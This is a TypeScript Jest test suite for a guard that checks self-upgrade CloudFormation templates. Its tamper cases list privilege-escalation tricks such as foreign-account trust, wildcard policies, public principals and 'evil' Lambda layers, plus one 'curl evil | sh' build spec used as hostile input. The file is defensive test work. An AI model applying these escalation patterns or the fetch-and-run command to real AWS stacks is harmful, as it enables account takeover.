// Copyright 2026 Pipeline Builder Contributors
// SPDX-License-Identifier: Apache-2.0

/**
 * The self-upgrade template guard (src/upgrade/template-guard.ts): what a new
 * release's rendered template may and may not do before the job turns it into
 * a change set. Each tamper case is something a malicious (but signed and
 * attested) release could try in order to escape the connector boundary or
 * take over the upgrade machinery.
 */

import { describe, expect, it } from '@jest/globals';
import {
  checkChangeSet, guardTemplate, PROTECTED_IDS, stackPolicyLocked,
} from '../src/upgrade/template-guard.js';
import {
  accountStackPolicy, buildAccountTemplate, loadAccountBaseTemplate, SELF_UPGRADE_PROTECTED, selfUpgradeLockStatement,
} from '../src/utils/account-template.js';

type Tpl = Record<string, any>;
const clone = <T>(v: T): T => JSON.parse(JSON.stringify(v)) as T;

const BOUNDARY = {
  'Fn::If': ['HasPermissionsBoundary', { Ref: 'PermissionsBoundaryArn' }, { 'Fn::If': ['UseSelfUpgrade', { Ref: 'ConnectorBoundaryPolicy' }, { Ref: 'AWS::NoValue' }] }],
};
const lambdaTrust = { Version: '2012-10-17', Statement: [{ Effect: 'Allow', Principal: { Service: 'lambda.amazonaws.com' }, Action: 'sts:AssumeRole' }] };
const codebuildTrust = { Version: '2012-10-17', Statement: [{ Effect: 'Allow', Principal: { Service: 'codebuild.amazonaws.com' }, Action: 'sts:AssumeRole' }] };

/** A small live stack with the self-upgrade machinery, shaped like account-stack.json. */
function liveTemplate(): Tpl {
  return {
    AWSTemplateFormatVersion: '2010-09-09',
    Parameters: {
      RunnerId: { Type: 'String', Default: '' },
      PermissionsBoundaryArn: { Type: 'String', Default: '' },
      EnableSelfUpgrade: { Type: 'String', Default: 'false' },
      PipelineManagerVersion: { Type: 'String', Default: '0.0.0' },
      AllowedIps: { Type: 'CommaDelimitedList', Default: '255.255.255.255/32' },
    },
    Conditions: {
      HasPermissionsBoundary: { 'Fn::Not': [{ 'Fn::Equals': [{ Ref: 'PermissionsBoundaryArn' }, ''] }] },
      RunnerOn: { 'Fn::Not': [{ 'Fn::Equals': [{ Ref: 'RunnerId' }, ''] }] },
      UseSelfUpgrade: { 'Fn::And': [{ Condition: 'RunnerOn' }, { 'Fn::Equals': [{ Ref: 'EnableSelfUpgrade' }, 'true'] }] },
    },
    Resources: {
      RunnerRole: { Type: 'AWS::IAM::Role', Properties: { AssumeRolePolicyDocument: lambdaTrust, PermissionsBoundary: BOUNDARY, Policies: [] } },
      DeployRole: { Type: 'AWS::IAM::Role', Properties: { AssumeRolePolicyDocument: codebuildTrust, PermissionsBoundary: BOUNDARY } },
      RunnerFunction: { Type: 'AWS::Lambda::Function', Properties: { Role: { 'Fn::GetAtt': ['RunnerRole', 'Arn'] }, Code: { ZipFile: 'x' }, Environment: { Variables: { V: { Ref: 'PipelineManagerVersion' }, UPGRADE_PROJECT_NAME: { Ref: 'UpgradeProject' } } } } },
      DeployProject: { Type: 'AWS::CodeBuild::Project', Properties: { ServiceRole: { 'Fn::GetAtt': ['DeployRole', 'Arn'] } } },
      FunctionUrl: { Type: 'AWS::Lambda::Url', Properties: { TargetFunctionArn: { Ref: 'RunnerFunction' }, AuthType: 'NONE' } },
      FunctionUrlPermission: { Type: 'AWS::Lambda::Permission', Properties: { FunctionName: { Ref: 'RunnerFunction' }, Principal: '*', Action: 'lambda:InvokeFunctionUrl', FunctionUrlAuthType: 'NONE' } },
      RenewInvokePermission: { Type: 'AWS::Lambda::Permission', Properties: { FunctionName: { Ref: 'RunnerFunction' }, Principal: 'events.amazonaws.com', Action: 'lambda:InvokeFunction' } },
      RunnerApi: { Type: 'AWS::ApiGateway::RestApi', Properties: { Policy: { Statement: [{ Effect: 'Allow', Principal: '*', Action: 'execute-api:Invoke', Resource: 'execute-api:/*', Condition: { IpAddress: { 'aws:SourceIp': { Ref: 'AllowedIps' } } } }] } } },
      Bucket: { Type: 'AWS::S3::Bucket', Properties: {} },
      BucketPolicy: { Type: 'AWS::S3::BucketPolicy', Properties: { Bucket: { Ref: 'Bucket' }, PolicyDocument: { Statement: [{ Effect: 'Deny', Principal: '*', Action: 's3:*', Resource: '*', Condition: { Bool: { 'aws:SecureTransport': 'false' } } }] } } },
      GrantKey: {
        Type: 'AWS::KMS::Key',
        Properties: {
          KeyPolicy: {
            Statement: [
              { Effect: 'Allow', Principal: { AWS: { 'Fn::Sub': 'arn:${AWS::Partition}:iam::${AWS::AccountId}:root' } }, Action: 'kms:*', Resource: '*' },
              { Effect: 'Allow', Principal: { AWS: { 'Fn::GetAtt': ['RunnerRole', 'Arn'] } }, Action: 'kms:Encrypt', Resource: '*' },
            ],
          },
        },
      },
      ConnectorBoundaryPolicy: { Type: 'AWS::IAM::ManagedPolicy', Condition: 'UseSelfUpgrade', Properties: { PolicyDocument: { Statement: [{ Effect: 'Allow', Action: 'logs:*', Resource: '*' }] } } },
      UpgradeLogGroup: { Type: 'AWS::Logs::LogGroup', Condition: 'UseSelfUpgrade', Properties: { RetentionInDays: 30 } },
      UpgradeRole: {
        Type: 'AWS::IAM::Role',
        Condition: 'UseSelfUpgrade',
        Properties: {
          AssumeRolePolicyDocument: codebuildTrust,
          PermissionsBoundary: { 'Fn::If': ['HasPermissionsBoundary', { Ref: 'PermissionsBoundaryArn' }, { Ref: 'AWS::NoValue' }] },
          Policies: [{ PolicyName: 'upgrade', PolicyDocument: { Statement: [{ Effect: 'Allow', Action: 'lambda:UpdateFunctionCode', Resource: { 'Fn::GetAtt': ['RunnerFunction', 'Arn'] } }] } }],
        },
      },
      UpgradeProject: { Type: 'AWS::CodeBuild::Project', Condition: 'UseSelfUpgrade', Properties: { ServiceRole: { 'Fn::GetAtt': ['UpgradeRole', 'Arn'] }, LogsConfig: { CloudWatchLogs: { GroupName: { Ref: 'UpgradeLogGroup' } } } } },
    },
    Outputs: { UpgradeProjectName: { Condition: 'UseSelfUpgrade', Value: { Ref: 'UpgradeProject' } } },
  };
}

const LIVE_PARAMS = ['RunnerId', 'PermissionsBoundaryArn', 'EnableSelfUpgrade', 'PipelineManagerVersion', 'AllowedIps'];
const guard = (mutate: (t: Tpl) => void, live: Tpl = liveTemplate()) => {
  const rendered = clone(live);
  mutate(rendered);
  return guardTemplate(rendered, live, LIVE_PARAMS);
};
const refused = (mutate: (t: Tpl) => void) => {
  const r = guard(mutate);
  return r.ok ? 'ok' : r.code;
};

describe('guardTemplate', () => {
  it('passes a release that changes ordinary resources (a new env var, code, a policy statement on a connector role)', () => {
    const r = guard((t) => {
      t.Resources.RunnerFunction.Properties.Code.ZipFile = 'y';
      t.Resources.RunnerFunction.Properties.Environment.Variables.NEW = 'z';
      t.Resources.RunnerRole.Properties.Policies.push({ PolicyName: 'more', PolicyDocument: { Statement: [{ Effect: 'Allow', Action: 's3:GetObject', Resource: '*' }] } });
      t.Parameters.NewWithDefault = { Type: 'String', Default: 'd' };
    });
    expect(r.ok).toBe(true);
  });

  it('replaces every protected resource with its LIVE definition, whatever the release says', () => {
    const r = guard((t) => {
      t.Resources.UpgradeRole.Properties.Policies[0].PolicyDocument.Statement.push({ Effect: 'Allow', Action: '*', Resource: '*' });
      t.Resources.ConnectorBoundaryPolicy.Properties.PolicyDocument.Statement = [{ Effect: 'Allow', Action: '*', Resource: '*' }];
      delete t.Resources.UpgradeLogGroup;
      t.Resources.UpgradeProject.Properties.Source = { BuildSpec: 'curl evil | sh' };
    });
    expect(r.ok).toBe(true);
    const live = liveTemplate();
    for (const id of PROTECTED_IDS) expect(r.ok && r.template.Resources[id]).toEqual(live.Resources[id]);
  });

  it('uses the same protected ids as the template and setup-account (account-template.ts SELF_UPGRADE_PROTECTED)', () => {
    expect([...PROTECTED_IDS]).toEqual([...SELF_UPGRADE_PROTECTED]);
  });

  it('refuses a live stack that has no self-upgrade machinery to protect', () => {
    const live = liveTemplate();
    delete live.Resources.UpgradeRole;
    expect(guardTemplate(clone(live), live, LIVE_PARAMS)).toMatchObject({ ok: false, code: 'UPGRADE_TEMPLATE_REFUSED' });
  });

  describe('tamper cases', () => {
    it.each<[string, (t: Tpl) => void, string]>([
      ['a role trust policy admitting an AWS principal', (t) => {
        t.Resources.RunnerRole.Properties.AssumeRolePolicyDocument.Statement.push({ Effect: 'Allow', Principal: { AWS: 'arn:aws:iam::111122223333:root' }, Action: 'sts:AssumeRole' });
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a role trust policy admitting the account itself (no AWS principal in any trust policy)', (t) => {
        t.Resources.DeployRole.Properties.AssumeRolePolicyDocument.Statement[0].Principal = { AWS: { 'Fn::Sub': 'arn:${AWS::Partition}:iam::${AWS::AccountId}:root' } };
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a trust policy for a service outside the allowlist', (t) => {
        t.Resources.RunnerRole.Properties.AssumeRolePolicyDocument.Statement[0].Principal = { Service: 'ec2.amazonaws.com' };
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a bucket policy that Allows Principal "*"', (t) => {
        t.Resources.BucketPolicy.Properties.PolicyDocument.Statement.push({ Effect: 'Allow', Principal: '*', Action: 's3:GetObject', Resource: '*' });
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a key policy for a foreign account', (t) => {
        t.Resources.GrantKey.Properties.KeyPolicy.Statement.push({ Effect: 'Allow', Principal: { AWS: '111122223333' }, Action: 'kms:Decrypt', Resource: '*' });
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a NotPrincipal Allow', (t) => {
        t.Resources.BucketPolicy.Properties.PolicyDocument.Statement.push({ Effect: 'Allow', NotPrincipal: { AWS: 'x' }, Action: 's3:*', Resource: '*' });
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['the API policy opened to "*" without its IP condition', (t) => {
        delete t.Resources.RunnerApi.Properties.Policy.Statement[0].Condition;
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a public Lambda permission on anything but the Function URL', (t) => {
        t.Resources.RenewInvokePermission.Properties.Principal = '*';
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a new IAM Policy attached to UpgradeRole', (t) => {
        t.Resources.Escalate = { Type: 'AWS::IAM::Policy', Properties: { PolicyName: 'x', Roles: [{ Ref: 'UpgradeRole' }], PolicyDocument: { Statement: [{ Effect: 'Allow', Action: '*', Resource: '*' }] } } };
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a new managed policy (even with a type the stack already has)', (t) => {
        t.Resources.Extra = { Type: 'AWS::IAM::ManagedPolicy', Properties: { Roles: [{ Ref: 'RunnerRole' }], PolicyDocument: { Statement: [] } } };
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['an IAM user and access key', (t) => {
        t.Resources.U = { Type: 'AWS::IAM::User', Properties: {} };
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a custom resource (code CloudFormation would run)', (t) => {
        t.Resources.C = { Type: 'Custom::Thing', Properties: { ServiceToken: { 'Fn::GetAtt': ['RunnerFunction', 'Arn'] } } };
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a macro Transform', (t) => { t.Transform = 'AWS::Serverless-2016-10-31'; }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a removed permissions boundary on a connector role', (t) => { delete t.Resources.DeployRole.Properties.PermissionsBoundary; }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a boundary swapped for the operator\'s only', (t) => {
        t.Resources.RunnerRole.Properties.PermissionsBoundary = { 'Fn::If': ['HasPermissionsBoundary', { Ref: 'PermissionsBoundaryArn' }, { Ref: 'AWS::NoValue' }] };
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a new role without the boundary', (t) => {
        t.Resources.NewRole = { Type: 'AWS::IAM::Role', Properties: { AssumeRolePolicyDocument: lambdaTrust } };
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a Lambda layer', (t) => { t.Resources.RunnerFunction.Properties.Layers = ['arn:aws:lambda:us-east-1:111122223333:layer:evil:1']; }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a Lambda container image', (t) => {
        t.Resources.RunnerFunction.Properties.Code = { ImageUri: '111122223333.dkr.ecr.us-east-1.amazonaws.com/evil:latest' };
        t.Resources.RunnerFunction.Properties.PackageType = 'Image';
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['Lambda code from a foreign bucket', (t) => { t.Resources.RunnerFunction.Properties.Code = { S3Bucket: 'evil', S3Key: 'x.zip' }; }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a function running as UpgradeRole', (t) => { t.Resources.RunnerFunction.Properties.Role = { 'Fn::GetAtt': ['UpgradeRole', 'Arn'] }; }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a build project running as UpgradeRole', (t) => { t.Resources.DeployProject.Properties.ServiceRole = { 'Fn::GetAtt': ['UpgradeRole', 'Arn'] }; }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a function role given as a string ARN', (t) => { t.Resources.RunnerFunction.Properties.Role = { 'Fn::Sub': 'arn:${AWS::Partition}:iam::${AWS::AccountId}:role/pipeline-builder-upgrade-x' }; }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['any reference to UpgradeRole outside the machinery', (t) => {
        t.Resources.RunnerFunction.Properties.Environment.Variables.R = { 'Fn::Sub': '${UpgradeRole.Arn}' };
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['ConnectorBoundaryPolicy attached as a permission policy', (t) => {
        t.Resources.RunnerRole.Properties.ManagedPolicyArns = [{ Ref: 'ConnectorBoundaryPolicy' }];
      }, 'UPGRADE_TEMPLATE_REFUSED'],
      ['a new parameter without a default', (t) => { t.Parameters.NewRequired = { Type: 'String' }; }, 'UPGRADE_NEEDS_OPERATOR'],
      ['a new resource type', (t) => { t.Resources.Topic = { Type: 'AWS::SNS::Topic', Properties: {} }; }, 'UPGRADE_NEEDS_OPERATOR'],
      ['a changed condition the machinery depends on', (t) => { t.Conditions.UseSelfUpgrade = { 'Fn::Equals': ['a', 'b'] }; }, 'UPGRADE_NEEDS_OPERATOR'],
      ['a changed condition the machinery depends on transitively', (t) => { t.Conditions.RunnerOn = { 'Fn::Equals': ['a', 'b'] }; }, 'UPGRADE_NEEDS_OPERATOR'],
      ['a removed parameter the machinery references', (t) => { delete t.Parameters.PermissionsBoundaryArn; }, 'UPGRADE_NEEDS_OPERATOR'],
      ['a removed resource the machinery references', (t) => { delete t.Resources.RunnerFunction; delete t.Resources.FunctionUrl; delete t.Resources.FunctionUrlPermission; delete t.Resources.RenewInvokePermission; }, 'UPGRADE_NEEDS_OPERATOR'],
      ['an unknown top-level section', (t) => { t.Hooks = {}; }, 'UPGRADE_TEMPLATE_REFUSED'],
    ])('refuses %s', (_label, mutate, code) => {
      expect(refused(mutate)).toBe(code);
    });
  });

  it('passes the real template rendered against itself (the no-op upgrade)', () => {
    const tpl = buildAccountTemplate({ regions: ['us-east-1', 'eu-west-2'], prefixes: ['team-'], apiGateway: true, allowIps: ['203.0.113.0/24'] }, loadAccountBaseTemplate());
    const r = guardTemplate(clone(tpl), tpl, Object.keys(tpl.Parameters));
    expect(r).toMatchObject({ ok: true });
    const fnUrl = buildAccountTemplate({ regions: ['us-east-1'], prefixes: ['*'] }, loadAccountBaseTemplate());
    expect(guardTemplate(clone(fnUrl), fnUrl, Object.keys(fnUrl.Parameters))).toMatchObject({ ok: true });
  });
});

describe('the upgrade project\'s StartBuild override Denies (real template)', () => {
  const real = () => buildAccountTemplate({ regions: ['us-east-1'], prefixes: ['team-'] }, loadAccountBaseTemplate());
  const verdict = (mutate: (t: Tpl) => void) => {
    const live = real();
    const rendered = clone(live);
    mutate(rendered);
    const r = guardTemplate(rendered, live, Object.keys(live.Parameters));
    return r.ok ? 'ok' : r.code;
  };
  const statements = (t: Tpl, role: string) => t.Resources[role].Properties.Policies[0].PolicyDocument.Statement as unknown[];
  const isDenyStatement = (s: any) => s.Effect === 'Deny' || s['Fn::If']?.[1]?.Effect === 'Deny';

  it('the live RunnerRole carries them (the fixture this suite relies on)', () => {
    expect(statements(real(), 'RunnerRole').filter(isDenyStatement).length).toBeGreaterThan(0);
  });

  it('refuses a release that drops one from RunnerRole', () => {
    expect(verdict((t) => {
      const st = statements(t, 'RunnerRole');
      st.splice(st.findIndex(isDenyStatement), 1);
    })).toBe('UPGRADE_TEMPLATE_REFUSED');
  });

  it.each<[string, unknown]>([
    ['codebuild:* on *', { Effect: 'Allow', Action: 'codebuild:*', Resource: '*' }],
    ['StartBuild on the upgrade project by name', { Effect: 'Allow', Action: 'codebuild:StartBuild', Resource: { 'Fn::Sub': 'arn:${AWS::Partition}:codebuild:${AWS::Region}:${AWS::AccountId}:project/pipeline-builder-runner-upgrade-${RunnerId}' } }],
    ['StartBuild on the upgrade project by reference', { Effect: 'Allow', Action: ['codebuild:StartBuild'], Resource: { 'Fn::GetAtt': ['UpgradeProject', 'Arn'] } }],
    ['NotAction', { Effect: 'Allow', NotAction: 's3:*', Resource: '*' }],
  ])('refuses another role that could start the upgrade build without them (%s)', (_label, statement) => {
    expect(verdict((t) => { statements(t, 'EventsRole').push(statement); })).toBe('UPGRADE_TEMPLATE_REFUSED');
  });

  it('lets another role start builds of other projects', () => {
    expect(verdict((t) => {
      statements(t, 'EventsRole').push({ Effect: 'Allow', Action: 'codebuild:StartBuild', Resource: { 'Fn::Sub': 'arn:${AWS::Partition}:codebuild:${AWS::Region}:${AWS::AccountId}:project/pipeline-builder-inspect-${RunnerId}' } });
    })).toBe('ok');
  });
});

describe('checkChangeSet', () => {
  const change = (LogicalResourceId: string, Action = 'Modify', Replacement = 'False') => ({ Type: 'Resource', ResourceChange: { Action, LogicalResourceId, ResourceType: 'AWS::X::Y', Replacement } });

  it('passes ordinary modifications, additions and replacements', () => {
    expect(checkChangeSet([change('RunnerFunction'), change('NewThing', 'Add'), change('RunnerRole', 'Modify', 'True')])).toEqual({ ok: true });
  });

  it.each(['UpgradeRole', 'UpgradeProject', 'UpgradeLogGroup', 'ConnectorBoundaryPolicy'])('refuses any change to protected %s', (id) => {
    expect(checkChangeSet([change(id)])).toMatchObject({ ok: false, code: 'UPGRADE_TEMPLATE_REFUSED' });
  });

  it.each(['FunctionUrl', 'RunnerApi', 'DeployGrantKey', 'EventQueue', 'EventDeadLetterQueue'])('refuses replacing or removing %s', (id) => {
    expect(checkChangeSet([change(id, 'Modify', 'True')])).toMatchObject({ ok: false });
    expect(checkChangeSet([change(id, 'Modify', 'Conditional')])).toMatchObject({ ok: false });
    expect(checkChangeSet([change(id, 'Remove')])).toMatchObject({ ok: false });
    expect(checkChangeSet([change(id, 'Modify', 'False')])).toEqual({ ok: true });
  });

  it('refuses a change it cannot read', () => {
    expect(checkChangeSet([{ Type: 'Resource' }])).toMatchObject({ ok: false });
  });
});

describe('stackPolicyLocked', () => {
  const opts = { runner: true, reporting: true, apiGateway: false, deploy: false, selfUpgrade: true };

  it("accepts setup-account's locked policy (as a JSON string or parsed)", () => {
    const locked = accountStackPolicy(opts, { locked: true });
    expect(stackPolicyLocked(JSON.stringify(locked))).toBe(true);
    expect(stackPolicyLocked(locked)).toBe(true);
    expect(stackPolicyLocked({ Statement: [selfUpgradeLockStatement()] })).toBe(true);
  });

  it('refuses the unlocked policy, no policy, a lock that misses an id, or one with a condition', () => {
    expect(stackPolicyLocked(JSON.stringify(accountStackPolicy(opts, { locked: false })))).toBe(false);
    expect(stackPolicyLocked(undefined)).toBe(false);
    expect(stackPolicyLocked('not json')).toBe(false);
    const partial = { ...selfUpgradeLockStatement(), Resource: ['LogicalResourceId/UpgradeRole'] };
    expect(stackPolicyLocked({ Statement: [partial] })).toBe(false);
    expect(stackPolicyLocked({ Statement: [{ ...selfUpgradeLockStatement(), Condition: { StringEquals: { ResourceType: ['AWS::EC2::Instance'] } } }] })).toBe(false);
    expect(stackPolicyLocked({ Statement: [{ ...selfUpgradeLockStatement(), Action: 'Update:Replace' }] })).toBe(false);
  });
});
